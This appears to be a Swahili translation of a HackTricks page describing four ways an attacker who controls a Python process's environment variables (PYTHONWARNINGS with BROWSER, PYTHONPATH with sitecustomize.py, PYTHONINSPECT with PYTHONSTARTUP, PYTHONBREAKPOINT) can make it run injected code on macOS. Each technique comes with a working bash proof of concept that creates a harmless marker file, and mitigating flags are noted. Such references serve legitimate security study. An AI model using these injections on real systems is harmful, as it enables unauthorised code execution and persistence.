# <span class="translation-source-anchor" id="macos-python-application-injection"></span>Uingizaji wa programu ya Python kwenye macOS

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="via-the-pythonwarnings-and-browser-environment-variables"></span>Kupitia vigeu vya mazingira vya `PYTHONWARNINGS` na `BROWSER`

Ikiwa mshambulizi anaweza kudhibiti mazingira ya mchakato wa Python, mchanganyiko wa `PYTHONWARNINGS` na `BROWSER` unaweza kusababisha utekelezaji wa amri Python inapoingiza moduli ya `antigravity` wakati wa kuchakata chaguo la onyo lililotengenezwa kwa makusudi. Mbinu hii hutegemea `antigravity` kufungua URL kwa kutumia moduli ya Python ya `webbrowser`, ambayo huzingatia kigeu cha mazingira cha `BROWSER`.<sup>[[1]](#references)</sup>

```bash
# Generate an example Python script.
echo "print('hi')" > /tmp/script.py

# Create /tmp/hacktricks through the inherited environment.
PYTHONWARNINGS="all:0:antigravity.x:0:0" BROWSER="/bin/sh -c 'touch /tmp/hacktricks' #%s" python3 /tmp/script.py

# With isolated mode, inject the warning rule using -W instead.
BROWSER="/bin/sh -c 'touch /tmp/hacktricks' #%s" python3 -I -W all:0:antigravity.x:0:0 /tmp/script.py
```

## <span class="translation-source-anchor" id="via-pythonpath-and-sitecustomizepy"></span>Kupitia `PYTHONPATH` na `sitecustomize.py`

Wakati wa uanzishaji wa kawaida, moduli ya Python ya `site` huongeza njia mahususi za tovuti kisha hujaribu kuingiza moduli inayoitwa `sitecustomize`. Kwa kuweka saraka inayoweza kusomwa na mshambulizi mwanzoni mwa `PYTHONPATH`, mshambulizi anayethibiti mazingira ya mchakato anaweza kusababisha Python iingize programu hasidi kabla ya hati lengwa. Bendera ya `-S` huzima uanzishaji otomatiki wa `site`, ilhali hali ya kutengwa (`-I`) hupuuza `PYTHONPATH` na hujumuisha `-s` na `-E`.<sup>[[2]](#references)[[3]](#references)</sup>

```bash
mkdir -p /tmp/python-startup
cat >/tmp/python-startup/sitecustomize.py <<'EOF'
from pathlib import Path
Path('/tmp/python-sitecustomize-executed').touch()
EOF

PYTHONPATH=/tmp/python-startup python3 /tmp/script.py
```

Kwa udumishaji kupitia tovuti ya mtumiaji inayoweza kuandikwa badala ya `PYTHONPATH` iliyorithiwa, tazama [faili za uanzishaji za Python `.pth`, `.start`, na `usercustomize`](../../macos-auto-start-locations.md#python-startup-files-pth--usercustomize--sitecustomize).

## <span class="translation-source-anchor" id="via-pythoninspect-and-pythonstartup-after-a-script"></span>Kupitia `PYTHONINSPECT` na `PYTHONSTARTUP` baada ya hati

Kuanzia CPython 3.13, hati inayoanzishwa kwa `PYTHONINSPECT=1` huingia kwenye kipindi shirikishi inapokamilika. Ikiwa ingizo sanifu ni kituo cha maandishi na PyREPL inapatikana, kipindi hicho hutekeleza faili iliyotajwa na `PYTHONSTARTUP` **baada ya** hati lengwa na kabla ya kidokezo. Kwa hiyo, mshambulizi anayedhibiti vigeu vyote viwili vilivyorithiwa na faili ya uanzishaji inayosomeka anaweza kutekeleza msimbo katika mchakato lengwa bila kurekebisha hati yake. Hiki ni kichochezi cha baada ya hati, si ndoano ya kawaida ya uanzishaji.<sup>[[3]](#references)[[5]](#references)[[6]](#references)</sup>

```bash
cat >/tmp/python-post.py <<'EOF'
from pathlib import Path
Path('/tmp/python-post-executed').touch()
EOF

# Run from a terminal using CPython 3.13+; exit the resulting prompt with Ctrl-D.
PYTHONINSPECT=1 PYTHONSTARTUP=/tmp/python-post.py python3.13 /tmp/script.py
```

Mlolongo huu hautekelezi faili ya uanzishaji katika matoleo ya zamani ya CPython, ingizo sanifu lisilo la kituo cha maandishi, au wakati `PYTHON_BASIC_REPL` inalazimisha REPL ya msingi. `-E` na `-I` hupuuza vigeu vya `PYTHON*`. Kagua mazingira halisi ya mkalimani na kituo cha maandishi kabla ya kutegemea njia hii.<sup>[[3]](#references)[[5]](#references)</sup>

## <span class="translation-source-anchor" id="via-pythonbreakpoint"></span>Kupitia `PYTHONBREAKPOINT`

Tangu Python 3.7 (PEP 553), `breakpoint()` iliyojengewa ndani huingiza na kuita chochote ambacho `sys.breakpointhook` inaelekeza, na lengwa hilo huchukuliwa kutoka kwenye kigeu cha mazingira cha **`PYTHONBREAKPOINT`** (`package.module.callable`). Kuingiza moduli iliyotajwa na kuita chaguo la kukiita hutekelezwa kabla kitatuzi hakijaonekana kwa kawaida, kwa hivyo mshambulizi anayedhibiti mazingira ya mchakato unaofikia `breakpoint()` (jambo la kawaida katika hati za matengenezo/utatuzi, na wakati mwingine huachwa katika njia za uzalishaji) hupata uwezo wa kutekeleza msimbo.<sup>[[4]](#references)</sup>

```bash
cat >/tmp/bp.py <<'EOF'
import sys
print("before")
breakpoint(*sys.argv[1:])
EOF

# breakpoint() invokes the chosen callable with its arguments
PYTHONBREAKPOINT="os.system" python3 /tmp/bp.py "touch /tmp/py-bp-executed"
ls -la /tmp/py-bp-executed
```

Tofauti na `PYTHONWARNINGS`/`PYTHONPATH`, hii inahitaji lengwa lifikie kwa kweli mwito wa `breakpoint()`, lakini pia hufanya kazi kupitia **athari za kando za uingizaji** za moduli iliyotajwa pekee (ielekeze kwenye moduli yoyote inayoweza kuingizwa — kwa mfano, iliyowekwa mwanzoni mwa `PYTHONPATH` — ambayo msimbo wake wa kiwango cha juu hutekelezwa). Kuweka `PYTHONBREAKPOINT=0` huzima ndoano kabisa.



## <span class="translation-source-anchor" id="references"></span>Marejeleo

- [1] [Kudukua kwa kutumia Vigeu vya Mazingira - elttam](https://www.elttam.com/blog/env/)
- [2] [site — Hooki ya usanidi mahususi wa tovuti](https://docs.python.org/3/library/site.html)
- [3] [Kiolesura cha mstari wa amri na mazingira ya Python](https://docs.python.org/3/using/cmdline.html)
- [4] [PEP 553 — breakpoint() iliyojengewa ndani na PYTHONBREAKPOINT](https://peps.python.org/pep-0553/)
- [5] [Uelekezaji wa REPL ya mkalimani wa CPython (`Modules/main.c`)](https://github.com/python/cpython/blob/v3.15.2/Modules/main.c)
- [6] [Utekelezaji wa faili ya kuanzisha ya PyREPL ya CPython (`Lib/_pyrepl/main.py`)](https://github.com/python/cpython/blob/v3.15.2/Lib/_pyrepl/main.py)
{{#include ../../../banners/hacktricks-training.md}}
